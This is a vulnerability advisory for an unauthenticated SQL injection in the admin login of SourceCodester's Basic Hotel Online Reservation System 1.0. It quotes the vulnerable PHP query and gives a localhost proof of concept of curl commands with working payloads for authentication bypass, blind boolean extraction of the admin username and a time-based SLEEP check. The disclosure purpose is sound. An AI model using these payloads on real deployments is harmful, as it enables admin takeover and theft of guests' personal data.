# SourceCodester Basic Hotel Online Reservation System 1.0 — Unauthenticated SQL Injection in admin/login.php

## Product
- **Product:** Basic Hotel Online Reservation System (HOR)
- **Vendor:** SourceCodester (author: janobe)
- **Version:** 1.0
- **Download:** https://www.sourcecodester.com/ (Basic Hotel Online Reservation System using PHP)

## Vulnerability
- **Type:** SQL Injection (CWE-89) → authentication bypass / full database read
- **Authentication required:** No (pre-authentication; this is the admin login endpoint)
- **Affected file:** `admin/login.php` (line 5), reached by posting the login form in `admin/index.php`
- **Affected parameters:** `username`, `password`
- **Endpoint:** `POST /HOR/admin/index.php` with `username`, `password`, `login=1`

The credentials are taken directly from `$_POST` and concatenated into the query without escaping or parameterization:

```php
$query = $conn->query("SELECT * FROM `admin` WHERE `username` = '$username' && `password` = '$password'") or die(mysqli_error());
```

## Proof of Concept
Tested on a local deployment (PHP 7.4 + MariaDB 10.6) at `http://127.0.0.1:8081/HOR/`.

**Baseline** — wrong creds return "Invalid username or password":
```bash
curl -s "http://127.0.0.1:8081/HOR/admin/index.php" \
  --data-urlencode "username=nope" --data-urlencode "password=nope" --data "login=1"
```

**Boolean TRUE** — authentication bypassed (reaches the success branch):
```bash
curl -s "http://127.0.0.1:8081/HOR/admin/index.php" \
  --data-urlencode "username=' OR 1=1 -- -" --data-urlencode "password=x" --data "login=1"
```

**Boolean FALSE** — returns "Invalid username or password":
```bash
curl -s "http://127.0.0.1:8081/HOR/admin/index.php" \
  --data-urlencode "username=' OR 1=2 -- -" --data-urlencode "password=x" --data "login=1"
```

**Blind data exfiltration oracle** (first char of first admin username):
```bash
curl -s "http://127.0.0.1:8081/HOR/admin/index.php" \
  --data-urlencode "username=' OR (SELECT substring(username,1,1) FROM admin LIMIT 1)='A' -- -" \
  --data-urlencode "password=x" --data "login=1"
```

**Time-based confirmation** (~3s delay):
```bash
curl -s "http://127.0.0.1:8081/HOR/admin/index.php" \
  --data-urlencode "username=' OR SLEEP(3) -- -" --data-urlencode "password=x" --data "login=1"
```

Observed: `' OR 1=1 -- -` reaches the authenticated branch while `' OR 1=2 -- -` does not; the substring oracle distinguishes TRUE/FALSE and extracts the seeded admin username `Admin`; `SLEEP(3)` delays the response ~3.01s (baseline ~0.01s).

## Impact
An unauthenticated remote attacker can bypass the administrative authentication check and extract the entire database (admin credentials, guest PII, reservations) via blind boolean/time-based SQL injection. Full confidentiality compromise without any credentials.

## CVSS 3.1
9.8 (Critical) — `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`

## Discoverer
Shamsiddin Yuldashev
